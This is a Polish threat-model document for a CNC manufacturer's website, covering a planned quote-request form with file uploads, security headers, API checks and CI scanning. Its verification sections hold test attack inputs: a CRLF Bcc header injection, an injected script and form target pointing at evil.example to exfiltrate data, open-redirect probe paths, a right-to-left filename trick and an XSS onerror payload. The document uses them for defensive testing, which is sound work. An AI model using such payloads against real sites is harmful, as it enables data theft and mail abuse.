# Model zagrożeń strony HUB-CNC

Data: 2026-12-12. Stan kodu: commit `7e2facc` i zmiany z gałęzi `cez/f1c24949`.
Dziennik zadania: [.ai/runs/2026-12-12-threat-model.md](../../.ai/runs/2026-12-12-threat-model.md).

## 1. Zakres i ważne zastrzeżenie

Model obejmuje formularz zapytania ofertowego z uploadem plików oraz nagłówki HTTP całej strony.

**Formularz zapytania (E04) nie jest jeszcze wdrożony.** W kodzie nie ma trasy `/wycena/`, Server Action, portu `Mailer` ani adaptera Resend (`grep -rln "Mailer|resend|use server" packages/*/src` nic nie zwraca). Zagrożenia formularza opisują więc projekt z [E04](../../.ai/specs/2026-12-12-e04-inquiry.md) i [§7 oraz §12 standardów](../../.ai/specs/2026-12-12-engineering-standards.md). Kontrole przez API sprawdzają to, co dziś działa na zbudowanej stronie: mechanizm Server Actions w Next.js, który przejmie wysyłkę, oraz nagłówki HTTP. Wymagania z sekcji 6 trzeba zamienić w testy razem z implementacją E04.

## 2. Diagram

```mermaid
flowchart LR
  subgraph Internet["Internet (niezaufane)"]
    K["Klient / kupiec"]
    B["Bot, spamer, atakujący"]
  end

  subgraph Hosting["Hosting (granica: TLS, WAF/limiter platformy)"]
    S["Strony statyczne SSG<br/>/, /oferta/…, sitemap"]
    A["Server Action submitInquiry<br/>(E04, jeszcze nie ma)"]
    L[("Logi hostingu")]
  end

  subgraph Dostawca["Dostawca poczty (Resend, UE)"]
    M["API wysyłki"]
    ML[("Logi dostawcy")]
  end

  F[("Skrzynka firmy<br/>INQUIRY_TO_EMAIL")]
  C[("Skrzynka klienta<br/>potwierdzenie")]
  P["Stacja robocza CAD w firmie"]

  K -- "GET HTML, nagłówki CSP/HSTS" --> S
  K -- "POST multipart: pola + 0–5 plików" --> A
  B -. "T1 spam, T5 nadużycie,<br/>T2 złośliwy plik, T3 CRLF" .-> A
  B -. "T6 XSS/clickjacking<br/>bez pełnej CSP" .-> S
  A -- "T4 błędy bez PII" --> L
  A -- "RESEND_API_KEY<br/>wiadomość + załączniki" --> M
  M --> ML
  M -- "powiadomienie, Reply-To = klient" --> F
  M -. "T5 potwierdzenie na dowolny adres" .-> C
  F -- "T2 otwarcie pliku DWG/STEP/PDF" --> P
```

Granice zaufania: przeglądarka → hosting (dane i pliki od nieznanego nadawcy), hosting → dostawca poczty (sekret API, reputacja domeny firmy), skrzynka → stacja robocza (otwieranie niezaufanych plików CAD).

## 3. Chronione zasoby

| Zasób | Dlaczego ważny |
|---|---|
| Reputacja domeny poczty firmy (SPF, DKIM, DMARC) | Utrata oznacza, że oferty firmy trafiają do spamu u klientów. |
| Skrzynka i stacje robocze firmy | Tu trafiają i są otwierane załączniki od nieznanych nadawców. |
| Dane osobowe klientów (imię, e-mail, telefon, firma) i poufne rysunki | RODO i tajemnica handlowa klienta. |
| Klucz `RESEND_API_KEY` i limit wysyłek | Wyciek lub wyczerpanie limitu blokuje przyjmowanie zapytań. |
| Dostępność formularza i strony | Formularz jest głównym kanałem pozyskiwania zleceń. |

## 4. Zagrożenia

Ocena: prawdopodobieństwo (P) i wpływ (W) w skali 1–5, ryzyko = P × W. Oceny dotyczą stanu po wdrożeniu E04 z zabezpieczeniami ze specyfikacji, ale bez dodatkowych wymagań z sekcji 6.

| ID | Zagrożenie (STRIDE) | Scenariusz | Zabezpieczenia w projekcie | P | W | Ryzyko |
|---|---|---|---|---|---|---|
| T5 | Nadużycie endpointu jako bramki pocztowej (Spoofing, DoS) | Bot wpisuje cudzy adres w `email` i reklamę w `name` albo `company`. Potwierdzenie z domeny firmy trafia do ofiary, więc strona staje się reflektorem spamu. Masowe wywołania wyczerpują limit dostawcy. | Honeypot, potwierdzenie bez opisu i plików, sprawdzanie pochodzenia akcji, odbiorca firmy wyłącznie z konfiguracji. Limiter hostingu dopiero „jeśli pojawi się spam”. | 4 | 4 | **16** |
| T2 | Złośliwe pliki (Tampering, Elevation) | `rysunek.pdf.exe`, PDF z JavaScriptem, DWG z exploitem parsera albo nazwa z U+202E (`rysunek‮fdp.exe`) trafia do skrzynki i jest otwierana w programie CAD. | Lista rozszerzeń, sygnatury PDF/PNG/JPEG, sanityzacja nazw, brak zapisu na dysku, serwer nie otwiera plików. CAD często nie ma jednoznacznej sygnatury. | 3 | 4 | **12** |
| T6 | Brakujące nagłówki bezpieczeństwa (Tampering, Info disclosure) | Bez `default-src`, `script-src`, `form-action` i `base-uri` każdy przyszły błąd XSS (np. w stanie `invalid`, który odtwarza wpisane wartości) pozwala podmienić cel formularza i wyprowadzić rysunki oraz dane. | HSTS, `nosniff`, Referrer-Policy, Permissions-Policy, `frame-ancestors 'none'`. Przed tym zadaniem CSP miała tylko `frame-ancestors`. | 3 | 4 | **12** |
| T1 | Spam i boty (DoS) | Zautomatyzowane zgłoszenia zalewają skrzynkę i maskują prawdziwe zapytania. | Honeypot `website`, bez CAPTCHA z zagadką (WCAG). Turnstile lub limiter po stwierdzeniu spamu. | 5 | 2 | 10 |
| T4 | Wyciek danych osobowych w logach (Info disclosure) | `console.error(formData)`, wyjątek z treścią żądania, log dostawcy albo analityka z PII w URL. | §8.12: tylko kod błędu, numer zapytania, nazwa dostawcy. Bez PII w URL i analityce (E04). | 3 | 3 | 9 |
| T3 | Wstrzyknięcia w nagłówki e-mail (Tampering) | `email` lub `name` z `\r\nBcc:` dopisuje odbiorców albo zmienia temat. Nazwa pliku z CRLF psuje nagłówki MIME. | `z.email()` odrzuca białe znaki, Subject i Reply-To z wartości po walidacji, odbiorca z konfiguracji, API JSON dostawcy zamiast surowego SMTP. | 2 | 4 | 8 |

Trzy najpoważniejsze: **T5, T2 i T6**. Wszystkie trzy sprawdzono przez API (sekcja 5). Dla T4 wykonano dodatkową kontrolę logów.

## 5. Weryfikacja przez API

Środowisko: `pnpm build`, potem `next start` na porcie 3200 lub 3000, żądania `curl` i Playwright `request`. Każda kontrola ma trzy kroki: kontrolę pozytywną (czy mechanizm działa dla poprawnego ruchu), próbę ataku i stan po próbie.

### T5. Nadużycie endpointu jako bramki pocztowej

| Krok | Żądanie | Wynik |
|---|---|---|
| Kontrola pozytywna | `GET /` | 200, strona działa. `GET /wycena/` → 404: trasy formularza nie ma. |
| Atak 1 | `POST /` z `Next-Action: 0123…4567` (40 znaków), `text/plain` | 400 `Invalid Server Action request.` |
| Atak 2 | `POST` z `Origin: https://evil.example`, poprawnym formatem `Next-Action` (42 znaki), multipart z `email=victim@example.com\r\nBcc: list@example.com` i plikiem `rysunek.pdf.exe` | 409 (akcja nieznana), na każdej ścieżce z `sitemap.xml` kod 4xx bez stack trace w odpowiedzi |
| Stan po próbie | `GET /` | 200. W kodzie nie istnieje `Mailer`, więc żadna wiadomość nie mogła zostać wysłana. |

Wynik: **nie potwierdzono**, bo dziś nie ma powierzchni ataku. Test `a cross-origin multipart Server Action call is rejected and the site keeps serving` w [`e2e/security.spec.ts`](../../packages/app/e2e/security.spec.ts) pilnuje, żeby sfałszowane wywołanie akcji nigdy nie dało 2xx ani 5xx. Ryzyko przechodzi na E04 z wymaganiami W1–W4.

### T2. Złośliwe pliki

| Krok | Żądanie | Wynik |
|---|---|---|
| Kontrola pozytywna | `POST /` bez nagłówka akcji (`-d a=b`) | 200: Next zwraca stronę statyczną i ignoruje treść. Żadna trasa nie przyjmuje plików. |
| Atak | `POST /` z `Next-Action` i 3 MB losowych bajtów jako `x.exe`, obcy `Origin` | 400 po 2 ms. Treść nie trafia do żadnego handlera. |
| Stan po próbie | `GET /` → 200. Brak storage i zapisu na dysk w kodzie. | |

Wynik: **nie potwierdzono** (brak uploadu). Ten sam test E2E wysyła plik `rysunek.pdf.exe` z podwójnym rozszerzeniem. Domyślny limit ciała Server Action w Next.js to 1 MB, a E04 zakłada 4 000 000 bajtów plików, więc E04 musi świadomie ustawić `serverActions.bodySizeLimit` (W5).

### T6. Brakujące nagłówki bezpieczeństwa

| Krok | Żądanie | Wynik przed poprawką | Wynik po poprawce |
|---|---|---|---|
| Kontrola pozytywna | `curl -I /`, `/nie-istnieje/`, chunk `/_next/static/…js`, `/sitemap.xml` | HSTS, `nosniff`, Referrer-Policy, Permissions-Policy na wszystkich. CSP: tylko `frame-ancestors 'none'`. | Pełna bazowa CSP na wszystkich odpowiedziach |
| Atak | W przeglądarce wstrzyknięcie `<script src="https://evil.example/steal.js">` i formularza z `action="https://evil.example/collect"` | Brak `script-src`, `default-src` i `form-action`, więc przeglądarka nie miała czego egzekwować (wniosek z treści nagłówka) | Przeglądarka zgłasza `script-src-elem` i `form-action` dla `evil.example` i blokuje oba |
| Stan po próbie | URL i DOM strony | — | Strona zostaje na `localhost`, `<main>` istnieje, brak innych błędów w konsoli, własne skrypty nie łamią CSP |
| Atak dodatkowy | `GET /uslugi/toczenie-cnc/` (przekierowanie 308) | Odpowiedź 308 bez HSTS, `nosniff` i CSP | Bez zmian (ryzyko zaakceptowane, F2) |
| Atak dodatkowy | `//evil.example`, `/\evil.example`, `/oferta//evil.example`, `/%2F%2Fevil.example` | 308 na `localhost/evil.example…` albo 404 | Bez otwartego przekierowania |

Wynik: **potwierdzono dwa znaleziska** (sekcja 7, F1 i F2).

### Kontrola dodatkowa: T4, dane osobowe w logach

`POST /` z fałszywą akcją, ciasteczkiem `session=PII-COOKIE-123`, `X-Forwarded-For: 203.0.113.77` i polami `email=jan.kowalski.pii@example.com`, `phone=+48600111222`, plikiem `PII-FILENAME.pdf`, a także `GET /oferta/?email=…`. Kontrola pozytywna: serwer zalogował błąd (12 nowych linii). Wyszukanie znaczników PII w nowych liniach logu: **0 trafień**, a `GET /` po próbie zwraca 200. Obserwacja: każde sfałszowane wywołanie akcji zapisuje 12-liniowy stack trace, więc bot może zawyżać objętość logów (O1).

## 6. Wymagania dla E04 wynikające z modelu

Każde wymaganie ma zostać testem jednostkowym `submit-inquiry.test.ts` albo testem E2E przy implementacji E04.

- **W1 (T5).** Potwierdzenie do klienta nie zawiera żadnego wolnego tekstu od użytkownika (`name`, `company`, `material`). Zawiera tylko numer, stały tekst i dane firmy. Test: `name` z adresem URL nie pojawia się w treści ani w temacie potwierdzenia.
- **W2 (T5, T1).** Przed startem włączyć limiter platformy dla akcji (np. 5 żądań na 10 min na IP) i test 429 bez wywołania `Mailer`, zgodnie z E04. Nie czekać na pierwszy spam, bo reputacji domeny nie da się szybko odbudować.
- **W3 (T5).** Test sprawdzający, że akcja z obcym `Origin` (bez zgodnego `Host`/`X-Forwarded-Host`) jest odrzucana przez Next.js i nie wywołuje `Mailer`. Nie dodawać `serverActions.allowedOrigins` bez potrzeby.
- **W4 (T3).** Testy: CR, LF i `%0d%0a` w `email`, `name`, `serviceKey` i nazwie pliku dają `invalid` albo są usuwane. Temat budowany wyłącznie z numeru zapytania i klucza usługi. Adapter wysyła JSON do API dostawcy, a nie surowe nagłówki SMTP.
- **W5 (T2).** Ustawić `serverActions.bodySizeLimit` na limit z core powiększony o zmierzony narzut multipart. Testy: plik o 1 bajt za duży, szósty plik, `x.pdf.exe`, PDF z sygnaturą `MZ`, nazwa z U+202E, `../`, znakami sterującymi i długością > 200 znaków.
- **W6 (T2).** W treści powiadomienia dodać ostrzeżenie dla firmy, że pliki pochodzą od niezweryfikowanego nadawcy. Po stronie firmy włączyć skanowanie załączników w skrzynce, bo serwer strony z założenia ich nie otwiera.
- **W7 (T4).** Test, w którym `Mailer` rzuca wyjątek zawierający adres e-mail i treść, a przechwycony `console` nie zawiera żadnej wartości z formularza. Logować tylko kod błędu, numer i nazwę dostawcy.
- **W8 (T6).** Stan `invalid` odtwarza wartości wyłącznie przez React (bez `dangerouslySetInnerHTML`), a e-mail HTML escapuje wszystkie pola. Test z `<img src=x onerror=…>` w `message`.

## 7. Potwierdzone znaleziska i testy

| ID | Znalezisko | Waga | Stan | Test |
|---|---|---|---|---|
| F1 | CSP zawierała tylko `frame-ancestors`. Brak `default-src`, `script-src`, `object-src`, `base-uri` i `form-action`. | Średnia | **Naprawione** w [`next.config.ts`](../../packages/app/next.config.ts): bazowa CSP bez nonce, a `'unsafe-eval'` tylko w `next dev`. | `every page, the 404 page and static assets carry the full baseline CSP` oraz `the CSP blocks an injected foreign script and a foreign form target without breaking the page` |
| F2 | Odpowiedzi 308 (przekierowanie z konfiguracji i ukośnik końcowy) nie mają nagłówków bezpieczeństwa. Next.js zwraca `resHeaders: null` dla przekierowań w `resolve-routes.js`. | Niska | **Zaakceptowane**. Przekierowanie nie ma treści, a HSTS z pierwszej odpowiedzi 200 obowiązuje dla całej domeny. Do sprawdzenia na docelowym hostingu. | `redirect responses carry the security headers` oznaczony `test.fail()`. CI zgłosi, kiedy luka się zamknie. Dodatkowo `trailing-slash and config redirects never leave the site` |
| F3 | Akcje GitHub przypięte zmiennym tagiem (`@v5`), wykryte przez SAST (`github-actions-mutable-action-tag`). | Średnia (łańcuch dostaw) | **Naprawione**: przypięte do SHA commita z komentarzem wersji. | Zadanie `sast` w CI z regułami `p/github-actions` |
| O1 | Sfałszowane wywołanie akcji zapisuje 12-liniowy stack trace w logu serwera. | Informacyjna | Bez zmian. Bez PII, ale zawyża logi. Logi serwera nie są dostępne z poziomu Playwright, więc nie ma testu. Wrócić do tego przy W2. | brak |

`script-src 'unsafe-inline'` zostaje świadomie: Next.js wstawia skrypty inline (`self.__next_f.push`), a strony są statyczne, więc nonce wymagałby renderowania dynamicznego. Decyzja między nonce a `experimental.sri` należy do fazy 4 [specyfikacji monorepo](../../.ai/specs/2026-12-12-nextjs-monorepo.md). Dyrektywa `upgrade-insecure-requests` została pominięta, bo HSTS już wymusza HTTPS, a na `http://localhost` utrudniałaby testy.

## 8. Skany w CI

Oba skany działają w [`.github/workflows/ci.yml`](../../.github/workflows/ci.yml) przy każdym PR i pushu na `main`.

| Zadanie | Narzędzie | Co robi | Kiedy pada |
|---|---|---|---|
| `sast` | Semgrep 1.189.0 (obraz przypięty po digest) | Reguły `p/typescript`, `p/javascript`, `p/react`, `p/nextjs`, `p/secrets`, `p/github-actions` na plikach śledzonych przez git | Każde znalezisko (`--error`) |
| `dast` | OWASP ZAP 2.17.1 (`zaproxy/zap-stable`, digest), plan [`.zap/baseline.yaml`](../../.zap/baseline.yaml) | Build produkcyjny, `next start`, spider, dodatkowo 404, `sitemap.xml`, `robots.txt` i przekierowanie 308, skan pasywny. Raport HTML/MD jako artefakt i podsumowanie zadania. | Każdy alert od poziomu Low wzwyż, poza zaakceptowanym 10055 (`unsafe-inline`), obniżonym do Info |

Wyniki lokalne 2026-12-12: Semgrep 0 znalezisk (122 reguły, 152 pliki) po przypięciu akcji, wcześniej 4 (F3). ZAP: 0 High, 0 Medium, 0 Low, 2 Info (10055 `unsafe-inline`, 10019 brak `Content-Type` w 308). Kontrola negatywna bramki: ten sam plan na serwerze bez nagłówków (`python3 -m http.server`) dał 2 Medium i 2 Low oraz kod wyjścia 1.

Uruchomienie lokalne:

```sh
uvx --python 3.12 semgrep scan --error --metrics=off --config p/typescript --config p/javascript \
  --config p/react --config p/nextjs --config p/secrets --config p/github-actions
pnpm build && pnpm start --port 3000 &
TARGET_URL=http://localhost:3000/ REPORT_DIR=/tmp/zap-report zap.sh -cmd -autorun "$PWD/.zap/baseline.yaml"
```

`REPORT_DIR` musi istnieć przed uruchomieniem ZAP.

## 9. Czego te skany nie sprawdziły

- **Formularza i uploadu w ogóle.** Nie istnieją, więc ani Semgrep, ani ZAP nie widziały kodu `submitInquiry`, walidacji plików ani adaptera poczty. T1–T5 pozostają niezweryfikowane do czasu E04.
- **Aktywnych ataków.** ZAP działa w trybie pasywnym (spider + analiza odpowiedzi). Bez active scan nie było prób XSS, wstrzyknięć, fuzzingu parametrów ani ataków na Server Actions. Pierwszym kandydatem do active scan jest `/wycena/` po E04.
- **Logiki biznesowej:** odbicia potwierdzeń na cudze adresy (T5), limitów wysyłki, honeypota, kolejności wiadomości i stanów `unknown`/`failed`. Żaden skaner tego nie rozumie, dlatego są wymagania W1–W8 i testy w sekcji 7.
- **Zawartości plików.** Brak skanu antywirusowego i analizy PDF/CAD; serwer z założenia ich nie otwiera.
- **Hostingu produkcyjnego:** TLS, rzeczywistego HSTS po HTTPS (ZAP sprawdzał `http://localhost`, a reguła 10035 działa tylko po HTTPS), nagłówków dodawanych lub usuwanych przez CDN, limitu 413, WAF i limitera 429.
- **Poczty:** SPF, DKIM, DMARC, reputacji domeny, logów i retencji u dostawcy, regionu danych.
- **Logów:** Semgrep nie śledzi przepływu danych do `console.*` między plikami (reguły OSS są wewnątrzplikowe), a ZAP nie widzi logów serwera. T4 sprawdzono ręcznie (sekcja 5).
- **Zależności i łańcucha dostaw poza akcjami:** to robi istniejący `pnpm audit --prod` (tylko znane CVE, tylko zależności produkcyjne). Reguły Semgrep pobierane są z rejestru w chwili uruchomienia, więc zestaw reguł może się zmienić bez zmiany repozytorium.
- **Sekretów w historii gita:** `p/secrets` skanuje tylko bieżące pliki, nie historię commitów.
- **Przeglądarek innych niż Chromium:** testy CSP w Playwright działają w Chromium. WebKit i Firefox mogą raportować naruszenia CSP inaczej.
- **Dostępności i wydajności pod atakiem:** brak testów obciążeniowych i DoS.
